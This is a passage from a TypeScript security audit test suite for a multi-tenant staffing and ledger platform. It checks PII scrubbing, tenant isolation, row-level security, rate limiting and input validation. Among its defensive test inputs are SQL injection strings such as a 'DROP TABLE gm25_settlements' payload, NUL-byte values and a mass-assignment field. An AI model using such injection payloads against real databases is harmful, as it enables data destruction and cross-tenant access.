    generatedAtIso: '2026-12-31T12:00:00.000Z',
    ledgerRows: [row],
    musterRows: [],
    settlementRows: [],
  } as const;

  assert.throws(
    () => generateGm25AuditExport({ ...baseRequest, piiMode: 'REJECT' }),
    (err: unknown) => err instanceof Gm25AuditExportError && err.code === 'RAW_PII_DETECTED'
  );

  const scrubbed = generateGm25AuditExport({ ...baseRequest, piiMode: 'SCRUB' });
  assert.equal(scrubbed.csv.includes(SYN.aadhaarSpaced), false);
  assert.equal(scrubbed.canonicalJson.includes(SYN.aadhaarSpaced), false);

  // A NUL byte is rejected outright (even in SCRUB mode).
  assert.throws(
    () =>
      generateGm25AuditExport({
        ...baseRequest,
        piiMode: 'SCRUB',
        ledgerRows: [
          {
            ...row,
            eventId: 'evt\u0000gm25',
            actorUserId: 'user_alpha_01',
          },
        ],
      }),
    (err: unknown) => err instanceof Gm25AuditExportError && err.code === 'INVALID_INPUT'
  );

  // The acceptance runner's own zero-PII auditor agrees.
  assert.equal(hasZeroRawPiiInSerializedText(scrubbed.canonicalJson), true);
  assert.equal(hasZeroRawPiiInSerializedText(`id ${SYN.aadhaarSpaced}`), false);
  assert.equal(hasZeroRawPiiInSerializedText(`id ${SYN.pan}`), false);
  assert.equal(hasZeroRawPiiInSerializedText(`id ${SYN.mobile}`), false);
  assert.equal(hasZeroRawPiiInSerializedText(`id ${SYN.decimalGps}`), false);
});

test('OWASP A02/A09 — Raw PII & secret leakage: the PII scrubber middleware sanitizes request metadata', () => {
  const scrubber = createGm25PiiScrubberMiddleware();
  const metadata = scrubber.sanitizeRequestMetadata({
    method: 'POST',
    url: '/api/v1/public/demo-requests',
    headers: {
      authorization: SYN.bearer,
      cookie: SYN.cookieHeader,
      'x-csrf-token': 'c'.repeat(32),
    },
  } as unknown as IncomingMessage);
  const serialized = JSON.stringify(metadata);
  assert.equal(serialized.includes(SYN.bearerSecret), false);
  assert.equal(serialized.includes(SYN.cookieValue), false);
});

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A01 — CROSS-TENANT ID SPOOFING REJECTION
// ═══════════════════════════════════════════════════════════════════════════════

test('OWASP A01 — Cross-tenant spoofing: tenant identifiers are validated fail-closed', () => {
  assert.equal(validateTenantId('tenant_alpha_01'), 'tenant_alpha_01');

  const hostileTenants: readonly unknown[] = [
    'all',
    'GLOBAL',
    'wildcard',
    'any',
    'system_all',
    'ab',
    'tenant with space',
    "tenant'; DROP TABLE gm25_settlements; --",
    'tenant\u0000alpha',
    '',
    123,
    null,
    undefined,
    {},
  ];
  for (const hostile of hostileTenants) {
    assert.throws(
      () => validateTenantId(hostile),
      (err: unknown) =>
        err instanceof Gm25PgRepositoryError && err.code === 'INVALID_TENANT_ID',
      `hostile tenant id must fail closed: ${String(hostile)}`
    );
  }

  const hostileEntityIds: readonly unknown[] = [
    "ref'; DROP TABLE gm25_settlements; --",
    'ab',
    'ref with space',
    'ref\u0000null',
    123,
    null,
  ];
  for (const hostile of hostileEntityIds) {
    assert.throws(
      () => validateSafeEntityId(hostile, 'referenceId'),
      (err: unknown) =>
        err instanceof Gm25PgRepositoryError && err.code === 'INVALID_IDENTIFIER'
    );
  }
});

test('OWASP A01 — Cross-tenant spoofing: sql builders refuse a non-UUID tenant', () => {
  for (const hostile of ['tenant_alpha_01', 'all', '', '11111111-1111-1111-1111-111111111111']) {
    assert.throws(
      () =>
        buildAppendLedgerEventSql({
          tenantId: hostile,
          eventId: 'evt_gm25_0001',
          bookingId: 'bk_gm25_0001',
          seq: 1,
          eventType: 'BOOKING_DISPATCHED',
          actorUserId: 'user_alpha_01',
          actorRole: 'BUYER',
          prevHash: 'a'.repeat(64),
          payloadHash: 'b'.repeat(64),
          amountDeltaPaise: 10000n,
          workerFeePaise: 0n,
          occurredAtIso: '2026-12-31T12:00:00.000Z',
        }),
      (err: unknown) =>
        err instanceof Gm25SqlBuilderError && err.code === 'INVALID_TENANT_ID',
      `non-UUID tenant must fail closed: ${hostile}`
    );
  }
});

test('OWASP A01 — Cross-tenant spoofing: audit export rejects rows belonging to another tenant', () => {
  const request: Gm25AuditExportRequest = {
    tenantId: TENANT_A,
    generatedAtIso: '2026-12-31T12:00:00.000Z',
    ledgerRows: [
      {
        tenantId: TENANT_B,
        eventId: 'evt_gm25_0002',
        bookingId: 'bk_gm25_0002',
        seq: 1,
        eventType: 'BOOKING_DISPATCHED',
        actorUserId: 'user_beta_01',
        actorRole: 'BUYER',
        prevHash: 'a'.repeat(64),
        payloadHash: 'b'.repeat(64),
        amountDeltaPaise: 10000n,
        workerFeePaise: 0n,
        occurredAtIso: '2026-12-31T12:00:00.000Z',
      },
    ],
    musterRows: [],
    settlementRows: [],
  };

  assert.throws(
    () => generateGm25AuditExport(request),
    (err: unknown) => err instanceof Gm25AuditExportError && err.code === 'TENANT_MISMATCH'
  );

  // An invalid (non-UUID) tenant is rejected as well.
  assert.throws(
    () => generateGm25AuditExport({ ...request, tenantId: 'tenant_alpha_01', ledgerRows: [] }),
    (err: unknown) => err instanceof Gm25AuditExportError && err.code === 'INVALID_TENANT_ID'
  );
});

test('OWASP A01 — Cross-tenant spoofing: pg repositories always bind the tenant scope', async () => {
  interface RecordedCall {
    text: string;
    values: readonly unknown[];
  }
  const calls: RecordedCall[] = [];
  const recordingClient = {
    query: async <R>(text: string, values?: readonly unknown[]) => {
      calls.push({ text, values: values ?? [] });
      return { rows: [] as R[], rowCount: 0 };
    },
  } as unknown as PgPoolLike;

  const repository = new Gm25PublicIntakeRepository(recordingClient, { tenantId: 'tenant_alpha_01' });
  assert.equal(repository.isConfigured(), true);

  await repository.getDemoRequestByReference({
    tenantId: 'tenant_alpha_01',
    referenceId: 'demo_ref_0001',
  });

  assert.equal(calls.length, 1);
  assert.match(calls[0].text, /tenant_id\s*=\s*\$1/);
  assert.equal(calls[0].values[0], 'tenant_alpha_01');
  assert.equal(calls[0].values[1], 'demo_ref_0001');

  // A spoofed tenant cannot remove the scope predicate: it is still bound.
  await repository.getDemoRequestByReference({
    tenantId: 'tenant_beta_02',
    referenceId: 'demo_ref_0001',
  });
  assert.match(calls[1].text, /tenant_id\s*=\s*\$1/);
  assert.equal(calls[1].values[0], 'tenant_beta_02');

  // Wildcard tenants can never widen the scope.
  await assert.rejects(
    () => repository.getDemoRequestByReference({ tenantId: 'all', referenceId: 'demo_ref_0001' }),
    (err: unknown) =>
      err instanceof Gm25PgRepositoryError && err.code === 'INVALID_TENANT_ID'
  );

  // A missing pool fails closed with DB_UNCONFIGURED (never a fake fallback).
  assert.throws(
    () => assertPgClientConfigured(null),
    (err: unknown) =>
      err instanceof Gm25PgRepositoryError && err.code === 'DB_UNCONFIGURED' && err.status === 503
  );
  assert.equal(isGm25PgRepositoryError(new Gm25PgRepositoryError(400, 'X', 'y')), true);
});

test('OWASP A01 — Cross-tenant spoofing: canonical schema enforces tenant-scoped RLS on every tenant table', () => {
  const registry = validateCanonicalSchemaRegistry();
  assert.equal(registry.valid, true);
  assert.ok(registry.tableCount > 0);
  assert.ok(registry.totalColumns > 0);

  assert.equal(GM25_CANONICAL_RLS_EXPRESSION.includes('app.tenant_id'), true);
  assert.equal(GM25_CANONICAL_RLS_EXPRESSION.includes('tenant_id'), true);

  for (const spec of GM25_CANONICAL_TABLE_LIST) {
    if (!spec.isTenantOwned) continue;
    assert.equal(spec.enableRls, true, `${spec.canonicalName} must enable RLS`);
    assert.equal(spec.forceRls, true, `${spec.canonicalName} must force RLS`);
    assert.equal(
      spec.rlsPolicyExpression?.includes('app.tenant_id'),
      true,
      `${spec.canonicalName} RLS policy must bind app.tenant_id`
    );
    const columns = spec.columns.map((c) => c.name);
    assert.equal(columns.includes('tenant_id'), true);
    for (const uq of spec.uniqueConstraints) {
      assert.equal(uq.tenantScoped, true);
      assert.equal(uq.columns[0], 'tenant_id');
    }
  }

  // Alias resolution cannot be abused to reach an unregistered table.
  assert.equal(resolveCanonicalTableName('gm25_event_ledger_chain'), 'gm25_event_ledger_chain');
  assert.equal(resolveCanonicalTable('gm25_event_ledger_chain').isTenantOwned, true);
  assert.throws(() => resolveCanonicalTableName('gm25_not_a_table'));
});

test('OWASP A01 — Cross-tenant spoofing: the tenant ledger repository binds the tenant scope', async () => {
  interface RecordedCall {
    text: string;
    values: readonly unknown[];
  }
  const calls: RecordedCall[] = [];
  const recordingClient = {
    query: async <R>(text: string, values?: readonly unknown[]) => {
      calls.push({ text, values: values ?? [] });
      return { rows: [] as R[], rowCount: 0 };
    },
  } as unknown as PgPoolLike;

  const repository = new Gm25EventLedgerRepository(recordingClient);
  assert.equal(repository.isConfigured(), true);

  // The tenant id is validated before any SQL is issued.
  await assert.rejects(
    () =>
      repository.appendEntry({
        tenantId: 'all',
        input: {
          eventId: 'evt_gm25_0001',
          bookingId: 'bk_gm25_0001',
          stage: 'dispatch',
          occurredAtIso: '2026-12-31T12:00:00.000Z',
          actorId: 'user_alpha_01',
          metadata: {},
          financials: {
            workerWagePaise: 10000n,
            agencyCommissionPaise: 0n,
            platformFeePaise: 0n,
            workerFeePaise: 0n,
            grossTaxablePaise: 10000n,
            gstPaise: 0n,
            grossWithGstPaise: 10000n,
            tdsPaise: 0n,
            netPayablePaise: 10000n,
          },
        },
      }),
    (err: unknown) =>
      err instanceof Gm25PgRepositoryError && err.code === 'INVALID_TENANT_ID'
  );
  assert.equal(calls.length, 0, 'no SQL may be issued for an invalid tenant');
});

// ═══════════════════════════════════════════════════════════════════════════════
// ADDITIONAL ADVERSARIAL COVERAGE — rate limiting, intake masking, fixtures
// ═══════════════════════════════════════════════════════════════════════════════

test('OWASP A04 — Insecure design: rate limiting fails closed without a salt and never leaks PII in keys', () => {
  const prodLimiter = new Gm25RateLimitGuardLimiter({
    env: { NODE_ENV: 'production' },
    nowMs: () => 1_798_718_400_000,
  });
  const prodDecision = prodLimiter.checkAndConsume({
    destination: 'public.hotels.demo',
    clientIp: '203.0.113.10',
  });
  assert.equal(prodDecision.allowed, false);
  assert.equal(prodDecision.allowed === false && prodDecision.status, 503);

  const limiter = new Gm25RateLimitGuardLimiter({
    env: { GM25_RATE_LIMIT_SALT: TEST_RATE_LIMIT_SALT },
    nowMs: () => 1_798_718_400_000,
  });
  const key = limiter.computeBucketKey({
    destination: 'public.hotels.demo',
    clientIp: '203.0.113.11',
    contactEmail: SYN.email,
    contactPhone: SYN.mobile,
  });
  assert.equal(typeof key, 'string');
  assert.equal(key?.includes(SYN.email), false);
  assert.equal(key?.includes(SYN.mobile), false);
  assert.equal(key?.includes('203.0.113.11'), false);

  // The sliding window must eventually reject the 6th request in the window.
  let allowedCount = 0;
  let limited = false;
  for (let i = 0; i < 8; i += 1) {
    const decision = limiter.checkAndConsume({
      destination: 'public.hotels.demo',
      clientIp: '203.0.113.12',
    });
    if (decision.allowed) {
      allowedCount += 1;
    } else {
      limited = true;
      assert.equal(decision.allowed === false && decision.status, 429);
    }
  }
  assert.equal(allowedCount, 5);
  assert.equal(limited, true);

  // Client IP extraction prefers the first X-Forwarded-For hop.
  assert.equal(
    extractClientIpFromHeaders({
      headers: { 'x-forwarded-for': '203.0.113.20, 198.51.100.1' },
      socket: {} as never,
    }),
    '203.0.113.20'
  );
  assert.equal(typeof createGm25RateLimitMiddleware, 'function');
});

test('OWASP A01/A09 — Intake projection masks contact data and validation rejects raw PII', () => {
  const projection = buildPublicIntakeProjection({
    submissionType: 'DEMO_REQUEST',
    organizationName: 'Synthetic Convention Venue',
    contactEmail: SYN.email,
    summaryNote: 'Shift staffing enquiry',
  });
  assert.equal(projection.organizationNameMasked, 'S***');
  assert.equal(projection.contactEmailMasked?.includes(SYN.email), false);
  assert.equal(projection.contactHashSha256.length, 64);
  assert.equal(projection.contactHashSha256, sha256Hex(SYN.email.toLowerCase()));

  // Raw Aadhaar / PAN / mobile in free text is rejected.
  for (const hostile of [SYN.aadhaarSpaced, SYN.pan, SYN.mobile]) {
    const result = validatePublicDemoIntake({
      ...VALID_DEMO_BODY,
      shiftFocus: `Shift ${hostile}`,
    });
    assert.equal(result.ok, false);
    assert.equal(result.ok === false && result.code, 'RAW_PII_NOT_ALLOWED');
  }

  // Unknown fields are rejected (mass-assignment defence).
  const unknown = validatePublicDemoIntake({ ...VALID_DEMO_BODY, isAdmin: true });
  assert.equal(unknown.ok, false);
  assert.equal(unknown.ok === false && unknown.code, 'UNKNOWN_FIELDS');

  // The honeypot must stay empty.
  const honeypot = validatePublicDemoIntake({
    ...VALID_DEMO_BODY,
    website_url_trap: 'https://spam.example',
  });
  assert.equal(honeypot.ok, false);
  assert.equal(honeypot.ok === false && honeypot.code, 'HONEYPOT_TRIGGERED');

  // The support route enforces the same rules.
  const support = validatePublicSupportIntake({
    channel: 'VENUE_ENTERPRISE_DESK',
    city: 'VISAKHAPATNAM',
    subject: `Subject ${SYN.aadhaarSpaced}`,
    message: 'A synthetic support message body.',
  });
  assert.equal(support.ok, false);
  assert.equal(support.ok === false && support.code, 'RAW_PII_NOT_ALLOWED');
});

test('OWASP A04 — Insecure design: acceptance fixtures, receipts and liveness stay honest', async () => {
  const fixtures = createGm25AcceptanceAndChaosFixtures({ seed: 'audit-seed-2026' });
  const serialized = serializeFixtureGraphJson(fixtures);
  assert.equal(hasZeroRawPiiInSerializedText(serialized), true);
  assert.equal(Object.isFrozen(fixtures), true);

  const challan = fixtures.epfoEsicChallans.compliantPaid;
  const evaluation = evaluateEpfoEsicChallanRelease(challan);
  assert.equal(evaluation.allowed, true);
  assert.equal(evaluation.code, 'CHALLAN_COMPLIANT_RELEASED');

  // An unpaid challan must block the release fail-closed.
  const unpaid = evaluateEpfoEsicChallanRelease(fixtures.epfoEsicChallans.unpaidBlocked);
  assert.equal(unpaid.allowed, false);
  assert.equal(unpaid.code, 'EPFO_ESIC_CHALLAN_UNPAID');

  // The deep-freeze helper makes the fixture graph immutable.
  const frozen = deepFreeze({ nested: { value: 1 } });
  assert.equal(Object.isFrozen(frozen), true);
  assert.equal(Object.isFrozen(frozen.nested), true);

  // The receipt digest is tamper-evident.
  const body = {
    version: 'gm25-acceptance-runner-v1',
    overallPassed: true,
    zeroPiiVerified: true,
    workerFeeInvariantPaise: '0',
    paiseTotals: { workerFeePaise: '0' },
    stepResults: [],
    chaosResults: [],
  } as unknown as Parameters<typeof computeAcceptanceReceiptDigest>[0];
  const digest = computeAcceptanceReceiptDigest(body);
  assert.equal(digest.length, 64);
  const tampered = verifyAcceptanceReceipt({
    ...(body as unknown as Record<string, unknown>),
    receiptDigest: 'f'.repeat(64),
  } as never);
  assert.equal(tampered.ok, false);
  assert.equal(tampered.ok === false && tampered.code, 'RECEIPT_DIGEST_TAMPERED');

  // Liveness must never leak secrets.
  const livez = evaluateGm25Livez();
  assert.equal(livez.status, 'alive');
  assert.equal(typeof livez.uptimeSec, 'number');
  assert.equal(JSON.stringify(livez).includes(TEST_WEBHOOK_SECRET), false);
});

// ═══════════════════════════════════════════════════════════════════════════════
// MODULE COVERAGE GUARD — every server/gm25/* module must be exercised
// ═══════════════════════════════════════════════════════════════════════════════

test('Module coverage guard: every server/gm25/* module is exercised by this audit suite', () => {
  const here = path.dirname(fileURLToPath(import.meta.url));
  const gm25Dir = path.join(here, 'gm25');
  const modules = fs
    .readdirSync(gm25Dir)
    .filter((file) => file.endsWith('.ts') && !file.endsWith('.test.ts'))
    .sort();

  assert.ok(modules.length >= 15, `expected the full gm25 module set, found ${modules.length}`);

  const source = fs.readFileSync(path.join(here, 'v4Gm25SecurityAudit.test.ts'), 'utf8');
  for (const moduleFile of modules) {
    const moduleName = moduleFile.replace(/\.ts$/, '');
    assert.equal(
      source.includes(`./gm25/${moduleName}`),
      true,
      `audit suite must import server/gm25/${moduleFile}`
    );
  }
});
